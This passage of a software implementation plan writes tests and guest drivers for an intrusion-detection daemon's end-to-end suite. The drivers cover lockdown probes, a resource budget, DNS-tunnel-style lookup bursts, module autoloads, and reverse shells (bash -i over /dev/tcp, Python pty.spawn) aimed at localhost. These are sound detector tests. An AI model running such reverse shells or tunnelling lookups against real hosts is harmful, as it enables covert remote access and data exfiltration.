    for alert in out:
        print(json.dumps(reduce(alert), separators=(",", ":")))
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

- [ ] **Step 4: Run them and see them pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `35 passed`.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/gauntlet/drivers/alerts.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): the gauntlet reads alerts through sentinel alerts --json (S5 §4.2)

ListAlerts serves the whole store since S5 §2.6, so a restart forgets nothing.
The cursor is the newest alert's hash and time; a row's alerts are those after
the hash, asked from a minute before its time, one compact line each. This boot
is ts >= btime; the shutdown is a window up to the next boot's start.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 10: The lockdown probes and the budget, timed in the guest

**Files:**
- Create: `tests/e2e/gauntlet/drivers/sysrq_probe.py`, `shutdown_probe.py`, `budget.py`
- Modify: `tests/e2e/test_gauntlet_unit.py` (imports; new tests at the end of the drivers section)

s4-v2 4.2: "Timing rows run as guest-side drivers"; 4.3 step 6: "A probe unit armed beforehand with `Restart=always`, `RestartSec=0` comes back first, reads the kill time it recorded, and at ~7 s after it checks that an exec off `/usr` and a connect to the host fail with EPERM (positive controls ran before the kill); it writes one JSON line to the console"; step 7: "a `DefaultDependencies=no` transient service that ignores SIGTERM and holds `/dev/ttyS0` probes after `systemd-shutdown`'s broadcast: at ~1 s exec off `/usr` and a connect succeed, at ~7 s both fail with EPERM; it prints one JSON line"; step 5: "`sentineld` idle CPU < 1 % over 60 s, RSS ≤ 64 MiB". The probes run under `/usr/bin/python3` (the lockdown lets it run) and exec nothing off `/usr` but the copy under test. With `-I` a driver cannot import another, so the two probes each carry their two probe functions. The budget reads the unit cgroup's `cpu.stat` (the cgroup holds the daemon alone) and `/proc/<pid>/status` with its `Rss*` breakdown (read-mode procfs access to the daemon passes unreported since §1, plan amendment 14); `rows.py` does the arithmetic.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_gauntlet_unit.py`, add `import errno` and `import signal` to the plain imports, and append to the drivers section:

```python
def test_the_sysrq_probe_arms_with_its_controls_and_stamps_its_clock(tmp_path: Path) -> None:
    counter = AcceptCounter()
    try:
        proc = run_driver(
            "sysrq_probe.py", "--dir", str(tmp_path), "--host", "127.0.0.1", "--port", str(counter.port),
            "--beats", "3", "--once",
        )
        wait_for(lambda: counter.accepted == 1)
    finally:
        counter.close()

    assert proc.returncode == 0, proc.stderr
    assert json.loads((tmp_path / "state.json").read_text()) == {"controls": {"copy": 0, "usr": 0, "connect": 0}}
    assert float((tmp_path / "alive").read_text()) > 0
    assert os.access(tmp_path / "true", os.X_OK)
    assert not (tmp_path / "result.json").exists()


def test_the_sysrq_probe_reports_from_the_kill_time_it_recorded(tmp_path: Path) -> None:
    probe = load_driver("sysrq_probe.py")
    (tmp_path / "state.json").write_text(json.dumps({"controls": {"copy": 0, "usr": 0, "connect": 0}}))
    (tmp_path / "alive").write_text("100.000")
    printk, console = tmp_path / "printk", tmp_path / "console"
    printk.write_text("8\t4\t1\t7")
    console.write_text("")  # /dev/console exists; the probe opens it without O_CREAT
    clock = {"t": 100.05}
    counter = AcceptCounter()
    port = counter.port
    counter.close()

    result = probe.report(
        tmp_path, "127.0.0.1", port, 7.0, str(console),
        now=lambda: clock["t"], sleep=lambda s: clock.update(t=clock["t"] + s), printk=printk,
    )

    # No lockdown on the host: the copy is missing (ENOENT), /usr runs, the port is closed.
    assert (result["copy"], result["usr"], result["connect"]) == (errno.ENOENT, 0, errno.ECONNREFUSED)
    assert result["probe_at"] == pytest.approx(7.0) and result["restarted_after"] == pytest.approx(0.05)
    assert result["controls"] == {"copy": 0, "usr": 0, "connect": 0}
    assert printk.read_text() == "1"  # the console quieted again
    assert json.loads((tmp_path / "result.json").read_text()) == result
    line = console.read_text()
    assert line.startswith("GAUNTLET-SYSRQ ") and json.loads(line.removeprefix("GAUNTLET-SYSRQ ")) == result


def test_a_sysrq_probe_with_a_result_only_idles(tmp_path: Path) -> None:
    (tmp_path / "state.json").write_text('{"controls": {}}')
    (tmp_path / "result.json").write_text('{"done": true}')

    proc = run_driver("sysrq_probe.py", "--dir", str(tmp_path), "--host", "127.0.0.1", "--port", "9", "--once")

    assert proc.returncode == 0
    assert (tmp_path / "result.json").read_text() == '{"done": true}' and not (tmp_path / "alive").exists()


def test_the_shutdown_probe_times_its_probes_from_the_first_sigterm(tmp_path: Path) -> None:
    counter = AcceptCounter()
    tty = tmp_path / "tty"
    tty.write_text("")
    probe = subprocess.Popen(
        [
            sys.executable, "-I", str(DRIVERS / "shutdown_probe.py"), "--dir", str(tmp_path), "--host", "127.0.0.1",
            "--port", str(counter.port), "--tty", str(tty), "--early", "0.2", "--late", "0.5",
            "--exitrd", str(tmp_path / "no-exitrd"),
        ],
        stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True,
    )
    try:
        wait_for(lambda: (tmp_path / "armed").exists())
        probe.send_signal(signal.SIGHUP)  # ignored, as a tty hangup at the broadcast
        time.sleep(0.3)
        assert probe.poll() is None
        probe.send_signal(signal.SIGTERM)
        assert probe.wait(timeout=10) == 0, probe.stderr.read()
    finally:
        counter.close()
        if probe.poll() is None:
            probe.kill()

    line = tty.read_bytes().decode()  # read_text() would turn the CR LF into LF
    assert line.startswith("GAUNTLET-SHUTDOWN ") and line.endswith("\r\n")
    r = json.loads(line.removeprefix("GAUNTLET-SHUTDOWN "))
    # No lockdown on the host: every probe goes through, early and late.
    assert {k: r["early"][k] for k in ("copy", "connect")} == {"copy": 0, "connect": 0}
    assert {k: r["late"][k] for k in ("copy", "connect")} == {"copy": 0, "connect": 0}
    assert 0.2 <= r["early"]["at"] < r["late"]["at"] and r["late"]["at"] >= 0.5
    assert r["exitrd"] is False
    assert counter.accepted == 2


# A systemctl for the budget: MainPID 100, the unit's cgroup.
FAKE_SYSTEMCTL = """
import sys
args = sys.argv[1:]
if args[0] == "show":
    prop = next(a.split("=", 1)[1] for a in args if a.startswith("--property="))
    print({"MainPID": "100", "ControlGroup": "/aios_sentinel.slice/aios-sentinel.service"}[prop])
    sys.exit(0)
sys.exit(1)
"""


def test_the_budget_driver_reads_cpu_stat_and_the_rss_breakdown(tmp_path: Path) -> None:
    systemctl = tmp_path / "systemctl"
    systemctl.write_text(f"#!{sys.executable}\n{FAKE_SYSTEMCTL}")
    systemctl.chmod(0o755)
    unit_cgroup = tmp_path / "cgroup" / "aios_sentinel.slice" / "aios-sentinel.service"
    unit_cgroup.mkdir(parents=True)
    (unit_cgroup / "cpu.stat").write_text("usage_usec 123456\nuser_usec 100000\nsystem_usec 23456\n")
    (tmp_path / "proc" / "100").mkdir(parents=True)
    (tmp_path / "proc" / "100" / "status").write_text(
        "Name:\tsentineld\nVmRSS:\t   40960 kB\nRssAnon:\t   12288 kB\nRssFile:\t   28672 kB\nRssShmem:\t       0 kB\n"
    )

    proc = run_driver(
        "budget.py", "--systemctl", str(systemctl), "--cgroup-root", str(tmp_path / "cgroup"),
        "--proc", str(tmp_path / "proc"), "--seconds", "0.2",
    )

    assert proc.returncode == 0, proc.stderr
    m = json.loads(proc.stdout.splitlines()[-1])
    assert (m["pid0"], m["pid1"], m["usage_usec0"], m["usage_usec1"]) == (100, 100, 123456, 123456)
    assert (m["rss_kib"], m["rss_anon_kib"], m["rss_file_kib"], m["rss_shmem_kib"]) == (40960, 12288, 28672, 0)
    assert m["wall_s"] >= 0.2 and m["reader_pid"] > 0 and m["cgroup"] == str(unit_cgroup)


def test_cpu_stat_and_status_parsing_name_what_is_missing() -> None:
    budget = load_driver("budget.py")

    assert budget.usage_usec("usage_usec 5\nuser_usec 3\n") == 5
    assert budget.rss_kib("VmRSS:\t  7 kB\nRssFile:\t 3 kB\n") == {"VmRSS": 7, "RssFile": 3}
    with pytest.raises(ValueError, match="usage_usec"):
        budget.usage_usec("user_usec 3\n")
    with pytest.raises(ValueError, match="VmRSS"):
        budget.rss_kib("Name:\tx\n")
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k 'probe or budget or cpu_stat'`
Expected: 6 failed — the three drivers do not exist (`can't open file`, `FileNotFoundError`).

- [ ] **Step 3: Write the drivers**

Create `tests/e2e/gauntlet/drivers/sysrq_probe.py`:

```python
"""Guest driver: the SysRq row's lockdown probe (S5 §4.3 step 6).

It runs as gauntlet-sysrq-probe.service with Restart=always, RestartSec=0, PrivateTmp=yes,
ProtectSystem=strict and ReadWritePaths=DIR: a mount namespace copy, in which the lockdown
must still let /usr run (S5 §3.1; the pre-§3 mount-id check refused it).

First start (no DIR/state.json): copies /usr/bin/true to DIR/true and runs the positive
controls — the copy runs, /usr/bin/true runs, a connect to HOST:PORT opens — writes
DIR/state.json, then stamps its CLOCK_MONOTONIC into DIR/alive every 100 ms until SysRq-i
SIGKILLs it with everything else.
Second start (a state, no result): the kill came at most 100 ms after the last stamp. It
quiets the console (SysRq-i raised the kernel's console loglevel to 8), sleeps until
--probe-at seconds after the kill, runs the same three probes, writes DIR/result.json and
one line "GAUNTLET-SYSRQ <json>" to --console.
A start that finds a result idles: Restart=always must not probe twice.

    sysrq_probe.py --dir DIR --host H --port P [--probe-at 7] [--console /dev/console]
"""

from __future__ import annotations

import argparse
import json
import os
import shutil
import signal
import socket
import subprocess
import sys
import time
from pathlib import Path
from typing import Callable

TRUE = "/usr/bin/true"
PRINTK = Path("/proc/sys/kernel/printk")


def connect_errno(host: str, port: int, timeout: float = 2.0) -> int:
    """0 when a TCP connection opens, else its errno."""
    try:
        socket.create_connection((host, port), timeout=timeout).close()
    except OSError as err:
        return err.errno or -1
    return 0


def exec_errno(path: str) -> int:
    """0 when `path` starts (whatever it then does), else the errno of its execve."""
    try:
        subprocess.run(
            [path], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            timeout=10, check=False,
        )
    except OSError as err:
        return err.errno or -1
    return 0


def probes(d: Path, host: str, port: int) -> dict:
    return {"copy": exec_errno(str(d / "true")), "usr": exec_errno(TRUE), "connect": connect_errno(host, port)}


def write_json(path: Path, value: dict) -> None:
    tmp = path.with_name(f".{path.name}.tmp")
    tmp.write_text(json.dumps(value))
    os.replace(tmp, path)


def arm(d: Path, host: str, port: int, beats: int | None = None, beat: float = 0.1) -> None:
    shutil.copyfile(TRUE, d / "true")
    os.chmod(d / "true", 0o755)
    write_json(d / "state.json", {"controls": probes(d, host, port)})
    n = 0
    while beats is None or n < beats:
        (d / ".alive.tmp").write_text(f"{time.monotonic():.3f}")
        os.replace(d / ".alive.tmp", d / "alive")
        n += 1
        time.sleep(beat)


def quiet(printk: Path = PRINTK) -> None:
    """Console loglevel 1, as the harness's login sets it (dmesg -n 1)."""
    try:
        printk.write_text("1")
    except OSError:
        pass


def report(
    d: Path,
    host: str,
    port: int,
    probe_at: float,
    console: str,
    *,
    now: Callable[[], float] = time.monotonic,
    sleep: Callable[[float], None] = time.sleep,
    printk: Path = PRINTK,
) -> dict:
    started = now()
    quiet(printk)
    killed = float((d / "alive").read_text())
    wait = killed + probe_at - now()
    if wait > 0:
        sleep(wait)
    at = now() - killed
    result = {
        "restarted_after": started - killed,
        "probe_at": at,
        **probes(d, host, port),
        "controls": json.loads((d / "state.json").read_text())["controls"],
    }
    write_json(d / "result.json", result)
    fd = os.open(console, os.O_WRONLY | os.O_APPEND | os.O_NOCTTY)
    try:
        os.write(fd, f"GAUNTLET-SYSRQ {json.dumps(result)}\r\n".encode())
    finally:
        os.close(fd)
    return result


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--dir", type=Path, required=True)
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, required=True)
    parser.add_argument("--probe-at", type=float, default=7.0)
    parser.add_argument("--console", default="/dev/console")
    parser.add_argument("--beats", type=int, default=None, help="tests: stop arming after N stamps")
    parser.add_argument("--once", action="store_true", help="tests: return instead of idling")
    args = parser.parse_args(argv)
    if (args.dir / "result.json").exists():
        pass
    elif (args.dir / "state.json").exists():
        report(args.dir, args.host, args.port, args.probe_at, args.console)
    else:
        arm(args.dir, args.host, args.port, args.beats)
    while not args.once:
        signal.pause()
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

Create `tests/e2e/gauntlet/drivers/shutdown_probe.py`:

```python
"""Guest driver: the reboot row's lockdown probe (S5 §4.3 step 7).

It runs as gauntlet-shutdown-probe.service with DefaultDependencies=no in
gauntletprobe.slice (DefaultDependencies=no too), so the manager never stops it and it
lives until systemd-shutdown's final broadcast. It opens --tty first and holds it, copies
/usr/bin/true to DIR/true, writes DIR/armed, ignores SIGHUP, and takes the first SIGTERM —
that broadcast; the daemon gets its own and exits — as time zero. At --early seconds a copy
of /usr/bin/true runs and a connect to HOST:PORT opens: the daemon's last beat is under
1.5 s old. At --late seconds both fail with EPERM: lockdown_after (5 s) has passed. It also
records whether --exitrd exists (an exitrd built for this shutdown). Then it writes one line
"GAUNTLET-SHUTDOWN <json>" to the tty and exits, so systemd-shutdown goes on.

    shutdown_probe.py --dir DIR --host H --port P [--tty /dev/ttyS0] [--early 1] [--late 7]
                      [--exitrd /run/initramfs/shutdown]
"""

from __future__ import annotations

import argparse
import json
import os
import shutil
import signal
import socket
import subprocess
import sys
import time
from pathlib import Path

TRUE = "/usr/bin/true"


def connect_errno(host: str, port: int, timeout: float = 2.0) -> int:
    """0 when a TCP connection opens, else its errno."""
    try:
        socket.create_connection((host, port), timeout=timeout).close()
    except OSError as err:
        return err.errno or -1
    return 0


def exec_errno(path: str) -> int:
    """0 when `path` starts (whatever it then does), else the errno of its execve."""
    try:
        subprocess.run(
            [path], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            timeout=10, check=False,
        )
    except OSError as err:
        return err.errno or -1
    return 0


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--dir", type=Path, required=True)
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, required=True)
    parser.add_argument("--tty", default="/dev/ttyS0")
    parser.add_argument("--early", type=float, default=1.0)
    parser.add_argument("--late", type=float, default=7.0)
    parser.add_argument("--exitrd", default="/run/initramfs/shutdown")
    args = parser.parse_args(argv)

    tty = os.open(args.tty, os.O_WRONLY | os.O_APPEND | os.O_NOCTTY)
    shutil.copyfile(TRUE, args.dir / "true")
    os.chmod(args.dir / "true", 0o755)
    times: list[float] = []

    def on_term(signum: int, frame: object) -> None:
        if not times:
            times.append(time.monotonic())

    signal.signal(signal.SIGTERM, on_term)
    signal.signal(signal.SIGHUP, signal.SIG_IGN)
    (args.dir / "armed").write_text(str(os.getpid()))
    while not times:
        time.sleep(0.05)  # interrupted by the SIGTERM; no race with a check-then-pause
    t0 = times[0]

    def probe_at(seconds: float) -> dict:
        wait = t0 + seconds - time.monotonic()
        if wait > 0:
            time.sleep(wait)
        at = time.monotonic() - t0
        return {"at": at, "copy": exec_errno(str(args.dir / "true")), "connect": connect_errno(args.host, args.port)}

    early = probe_at(args.early)
    exitrd = Path(args.exitrd).exists()
    late = probe_at(args.late)
    result = {"early": early, "late": late, "exitrd": exitrd}
    os.write(tty, f"GAUNTLET-SHUTDOWN {json.dumps(result)}\r\n".encode())
    os.close(tty)
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

Create `tests/e2e/gauntlet/drivers/budget.py`:

```python
"""Guest driver: the budget row (S5 §4.3 step 5, core spec §13), timed in the guest.

sentineld's CPU time over --seconds from its unit cgroup's cpu.stat (usage_usec; the cgroup
holds sentineld alone), and its VmRSS with RssAnon, RssFile and RssShmem from
/proc/<pid>/status (read-mode procfs access to the daemon passes unreported since S5 §1).
RssFile holds the BPF ring mappings (EVENTS 8 MiB and COMMITS 4 MiB) once their pages
are touched. Prints one JSON line of raw numbers; the harness does the arithmetic
(rows.budget_problems).
"""

from __future__ import annotations

import argparse
import json
import os
import subprocess
import sys
import time
from pathlib import Path

RSS_KEYS = ("VmRSS", "RssAnon", "RssFile", "RssShmem")


def prop(unit: str, name: str, systemctl: str) -> str:
    out = subprocess.run(
        [systemctl, "show", f"--property={name}", "--value", unit], capture_output=True, text=True, check=True
    )
    return out.stdout.strip()


def usage_usec(cpu_stat: str) -> int:
    for line in cpu_stat.splitlines():
        key, _, value = line.partition(" ")
        if key == "usage_usec":
            return int(value)
    raise ValueError("no usage_usec in cpu.stat")


def rss_kib(status: str) -> dict[str, int]:
    out: dict[str, int] = {}
    for line in status.splitlines():
        key, _, rest = line.partition(":")
        if key in RSS_KEYS:
            out[key] = int(rest.split()[0])
    if "VmRSS" not in out:
        raise ValueError("no VmRSS in status")
    return out


def measure(args: argparse.Namespace) -> dict:
    pid0 = int(prop(args.unit, "MainPID", args.systemctl))
    cgroup = Path(args.cgroup_root) / prop(args.unit, "ControlGroup", args.systemctl).lstrip("/")
    usage0 = usage_usec((cgroup / "cpu.stat").read_text())
    t0 = time.monotonic()
    time.sleep(args.seconds)
    usage1 = usage_usec((cgroup / "cpu.stat").read_text())
    wall = time.monotonic() - t0
    pid1 = int(prop(args.unit, "MainPID", args.systemctl))
    rss = rss_kib((Path(args.proc) / str(pid1) / "status").read_text())
    return {
        "reader_pid": os.getpid(), "pid0": pid0, "pid1": pid1, "cgroup": str(cgroup),
        "usage_usec0": usage0, "usage_usec1": usage1, "wall_s": wall,
        "rss_kib": rss["VmRSS"], "rss_anon_kib": rss.get("RssAnon", 0),
        "rss_file_kib": rss.get("RssFile", 0), "rss_shmem_kib": rss.get("RssShmem", 0),
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--unit", default="aios-sentinel.service")
    parser.add_argument("--systemctl", default="systemctl")
    parser.add_argument("--cgroup-root", default="/sys/fs/cgroup")
    parser.add_argument("--proc", default="/proc")
    parser.add_argument("--seconds", type=float, default=60.0)
    print(json.dumps(measure(parser.parse_args(argv))))
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

- [ ] **Step 4: Run them and see them pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `41 passed`.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/gauntlet/drivers tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): guest probes for the SysRq gap and the shutdown, and the budget (S5 §4.3)

The SysRq probe runs its positive controls, stamps its clock until the kill,
and after its restart probes 7 s past the stamp; the shutdown probe takes the
final broadcast as time zero and probes at 1 s and 7 s. The budget reads the
unit cgroup's CPU time and the RSS breakdown, ring mappings included.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 11: Beacon report, DNS lookups, device discovery, autoload, pid announcement, reverse shells

**Files:**
- Create: `tests/e2e/gauntlet/drivers/beacon_report.py`, `dns_burst.py`, `devices.py`, `autoload.py`, `as_pid.sh`, `revshell_bash.sh`, `revshell_py.sh`
- Modify: `tests/e2e/test_gauntlet_unit.py` (imports; new tests at the end of the drivers section)
- Modify: `Makefile` (`BASH_SCRIPTS`)

The remaining guest pieces: the beacon's log as one JSON result; 50 lookups of random high-entropy labels (resolved via NSS) for the DNS row; the virtio keyboard's event node (found by its device name) and a module from `/usr` that is not loaded yet; the user's module autoloads (`module-autoload-user`, S5 §3.5, the way the VM scenario's `autoload.c` asks); `as_pid.sh`, which announces its pid in the helpers' protocol and becomes a stock command (`kill`, `umount`, `ln`, `chattr`, `modprobe`) so its alert matches by pid; and §14's two reverse shells — `bash -i` over `/dev/tcp` and Python's `pty.spawn` — each with the row's token in its argv. The shell drivers join `BASH_SCRIPTS`, so `make check` shellchecks them.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_gauntlet_unit.py`, add `import io` and `import random` to the plain imports, and append to the drivers section:

```python
def test_the_beacon_report_lists_every_attempt(tmp_path: Path) -> None:
    log = tmp_path / "beacon.log"
    log.write_text("# pid=4242 token=g213-ab\n1 1000 ok\n2 6010 ok\n3 11000 errno=111\n")

    proc = run_driver("beacon_report.py", str(log))

    assert json.loads(proc.stdout) == {
        "pid": 4242, "token": "g213-ab", "attempts": [[1, 1000, 0], [2, 6010, 0], [3, 11000, 111]]
    }


def test_dns_burst_asks_unique_high_entropy_names_under_its_domain() -> None:
    dns = load_driver("dns_burst.py")
    asked: list[str] = []

    def resolve(name: str, port: object) -> None:
        asked.append(name)
        raise socket.gaierror(socket.EAI_NONAME, "Name or service not known")

    result = dns.run(50, "g212-ab12cd34.test", resolve=resolve, rng=random.Random(7))

    assert (result["sent"], result["answered"], result["failed"]) == (50, 0, 50)
    assert len(set(asked)) == 50 and all(n.endswith(".g212-ab12cd34.test") for n in asked)
    assert all(len(n.split(".")[0]) == 24 for n in asked)
    assert result["min_bits"] > 3.5  # the detector's default entropy threshold
    assert dns.shannon("aaaa") == 0.0 and dns.shannon("ab") == 1.0


def test_the_virtio_keyboard_is_found_by_its_name(tmp_path: Path) -> None:
    devices = load_driver("devices.py")
    for n, name in ((0, "Power Button"), (3, "QEMU Virtio Keyboard")):
        node = tmp_path / "class" / "input" / f"event{n}" / "device"
        node.mkdir(parents=True)
        (node / "name").write_text(name + "\n")

    assert devices.keyboard(tmp_path) == "/dev/input/event3"
    assert devices.keyboard(tmp_path / "none") is None


def test_a_spare_module_is_not_loaded_and_comes_from_usr(tmp_path: Path) -> None:
    devices = load_driver("devices.py")
    (tmp_path / "module" / "nlmon").mkdir(parents=True)  # loaded already
    paths = {
        "vcan": None,  # not built
        "dummy": "/lib/modules/7.3.5/kernel/drivers/net/dummy.ko.zst",
        "ifb": "/usr/lib/modules/7.3.5/kernel/drivers/net/ifb.ko.zst",
    }

    assert devices.spare_module(sys_root=tmp_path, modinfo=paths.get) == "dummy"
    assert devices.spare_module(("nlmon", "vcan"), sys_root=tmp_path, modinfo=paths.get) is None


def test_autoload_asks_for_every_family_and_counts_the_refusals() -> None:
    autoload = load_driver("autoload.py")
    asked: list[int] = []

    class Sock:
        def close(self) -> None:
            pass

    def make_socket(family: int, kind: int, proto: int) -> Sock:
        asked.append(family)
        if family % 2:
            raise OSError(errno.EAFNOSUPPORT, "Address family not supported by protocol")
        return Sock()

    out = io.StringIO()
    autoload.run("g304-ab", make_socket=make_socket, out=out)

    text = out.getvalue().splitlines()
    assert re.fullmatch(r"GAUNTLET pid=\d+ token=g304-ab", text[0])
    assert asked == list(autoload.FAMILIES)
    refused = sum(1 for f in autoload.FAMILIES if f % 2)
    assert text[1] == f"GAUNTLET autoload refused={refused} of={len(autoload.FAMILIES)}"
    assert text[2] == "GAUNTLET-OK g304-ab"


def test_as_pid_announces_the_pid_its_command_keeps() -> None:
    proc = subprocess.run(
        ["bash", str(DRIVERS / "as_pid.sh"), "g400-00000000", "sh", "-c", "echo self=$$"],
        capture_output=True, text=True, timeout=10,
    )

    announced = re.search(r"^GAUNTLET pid=(\d+) token=g400-00000000$", proc.stdout, re.M).group(1)
    assert f"self={announced}" in proc.stdout


def test_the_shell_drivers_parse() -> None:
    for name in ("as_pid.sh", "revshell_bash.sh", "revshell_py.sh"):
        subprocess.run(["bash", "-n", str(DRIVERS / name)], check=True)


def test_the_bash_reverse_shell_puts_its_stdio_on_the_socket_and_its_token_in_argv() -> None:
    shells = AcceptCounter(hold=True)
    proc = subprocess.Popen(
        ["bash", str(DRIVERS / "revshell_bash.sh"), "127.0.0.1", str(shells.port), "g206-00000000"],
        stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    try:
        def argv() -> list[str]:
            return Path(f"/proc/{proc.pid}/cmdline").read_bytes().decode(errors="replace").split("\0")

        deadline = time.monotonic() + 10
        while shells.accepted < 1 or argv()[1:2] != ["-i"]:  # connected, then became bash -i
            assert time.monotonic() < deadline, "the reverse shell never connected and became bash -i"
            time.sleep(0.05)
        assert "g206-00000000" in argv()
        stdin = os.readlink(f"/proc/{proc.pid}/fd/0")
        assert stdin.startswith("socket:"), stdin  # what reverse-shell's stdio_socket sees
        assert os.readlink(f"/proc/{proc.pid}/fd/1") == stdin
    finally:
        shells.close()  # EOF on the socket: bash -i exits
        proc.wait(timeout=10)
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k 'beacon_report or dns_burst or keyboard or spare_module or autoload or as_pid or shell_drivers or reverse_shell'`
Expected: 8 failed — the drivers do not exist.

- [ ] **Step 3: Write the drivers**

Create `tests/e2e/gauntlet/drivers/beacon_report.py`:

```python
"""Guest driver: the simulated beacon's log as one JSON line (S5 §4.2, a timing row).

    beacon_report.py LOG   {"pid": P, "token": T, "attempts": [[n, ms, errno], ...]}

errno 0 is a connection that opened. Times are the beacon's own CLOCK_MONOTONIC
milliseconds; the harness computes the intervals (rows.beacon_problems).
"""

from __future__ import annotations

import json
import re
import sys
from pathlib import Path


def parse(text: str) -> dict:
    head = re.match(r"# pid=(\d+) token=(\S+)", text)
    if head is None:
        raise ValueError("no '# pid=… token=…' line: not a beacon log")
    attempts = []
    for line in text.splitlines()[1:]:
        n, ms, result = line.split()
        attempts.append([int(n), int(ms), 0 if result == "ok" else int(result.removeprefix("errno="))])
    return {"pid": int(head.group(1)), "token": head.group(2), "attempts": attempts}


if __name__ == "__main__":
    print(json.dumps(parse(Path(sys.argv[1]).read_text())))
```

Create `tests/e2e/gauntlet/drivers/dns_burst.py`:

```python
"""Guest driver: the DNS-tunnel row's lookups (S5 §4.1). COUNT lookups of a random
24-character [a-z0-9] label under DOMAIN through the system resolver (NSS → resolved), which
the row has pointed at the host's stub. Each label carries about 4.2 bits of entropy per
character, above the detector's 3.5. Prints one JSON line.

    dns_burst.py --count 50 --domain g212-ab12cd34.test
"""

from __future__ import annotations

import argparse
import json
import math
import random
import socket
import sys
from collections import Counter

ALPHABET = "abcdefghijklmnopqrstuvwxyz0123456789"


def label(rng: random.Random, length: int = 24) -> str:
    return "".join(rng.choice(ALPHABET) for _ in range(length))


def shannon(text: str) -> float:
    counts = Counter(text)
    return -sum(c / len(text) * math.log2(c / len(text)) for c in counts.values())


def run(count: int, domain: str, resolve=socket.getaddrinfo, rng: random.Random | None = None) -> dict:
    rng = rng or random.SystemRandom()
    answered = failed = 0
    bits = []
    for _ in range(count):
        first = label(rng)
        bits.append(shannon(first))
        try:
            resolve(f"{first}.{domain}", None)
            answered += 1
        except socket.gaierror:
            failed += 1
    return {"sent": count, "answered": answered, "failed": failed, "min_bits": min(bits)}


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--count", type=int, default=50)
    parser.add_argument("--domain", required=True)
    args = parser.parse_args(argv)
    print(json.dumps(run(args.count, args.domain)))
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

Create `tests/e2e/gauntlet/drivers/devices.py`:

```python
"""Guest driver: what the device and module rows need to find.

    devices.py keyboard       the QEMU virtio keyboard's event node (/dev/input/eventN)
    devices.py spare-module   a module that is not loaded and lives under /usr's
                              /usr/lib/modules (the silent /usr module load, S5 §3.5)

Prints the answer, or nothing and exit 1.
"""

from __future__ import annotations

import subprocess
import sys
from pathlib import Path
from typing import Callable

KEYBOARD = "QEMU Virtio Keyboard"
# Harmless network modules no boot loads; the first one not loaded yet is used.
SPARE_MODULES = ("nlmon", "vcan", "dummy", "ifb")


def keyboard(sys_root: Path = Path("/sys")) -> str | None:
    for event in sorted((sys_root / "class" / "input").glob("event*")):
        name = event / "device" / "name"
        if name.is_file() and name.read_text().strip() == KEYBOARD:
            return f"/dev/input/{event.name}"
    return None


def _modinfo(name: str) -> str | None:
    out = subprocess.run(["modinfo", "-n", name], capture_output=True, text=True)
    return out.stdout.strip() if out.returncode == 0 else None


def spare_module(
    candidates: tuple[str, ...] = SPARE_MODULES,
    sys_root: Path = Path("/sys"),
    modinfo: Callable[[str], str | None] = _modinfo,
) -> str | None:
    for module in candidates:
        if (sys_root / "module" / module).exists():
            continue
        path = modinfo(module)
        if path and path.startswith(("/usr/lib/modules/", "/lib/modules/")):  # /lib is /usr/lib
            return module
    return None


if __name__ == "__main__":
    what = sys.argv[1] if len(sys.argv) == 2 else ""
    answer = {"keyboard": keyboard, "spare-module": spare_module}.get(what, lambda: None)()
    if answer is None:
        sys.exit(1)
    print(answer)
```

Create `tests/e2e/gauntlet/drivers/autoload.py`:

```python
"""Guest driver: the module-autoload-user row (S5 §3.5), run as the user. It announces its pid
in the helpers' protocol, then asks for sockets of protocol families no loaded module
provides, so the kernel requests "net-pf-N" modules in this process's context (as the VM
scenario's autoload.c does), and prints how many were refused.

    autoload.py TOKEN
"""

from __future__ import annotations

import os
import socket
import sys
from typing import Callable, TextIO

FAMILIES = (4, 5, 9, 12, 19, 21, 29, 30, 35, 36, 37, 41, 42, 43)


def run(token: str, families: tuple[int, ...] = FAMILIES, make_socket: Callable = socket.socket, out: TextIO = sys.stdout) -> int:
    print(f"GAUNTLET pid={os.getpid()} token={token}", file=out, flush=True)
    refused = 0
    for family in families:
        try:
            make_socket(family, socket.SOCK_DGRAM, 0).close()
        except OSError:
            refused += 1
    print(f"GAUNTLET autoload refused={refused} of={len(families)}", file=out)
    print(f"GAUNTLET-OK {token}", file=out, flush=True)
    return 0


if __name__ == "__main__":
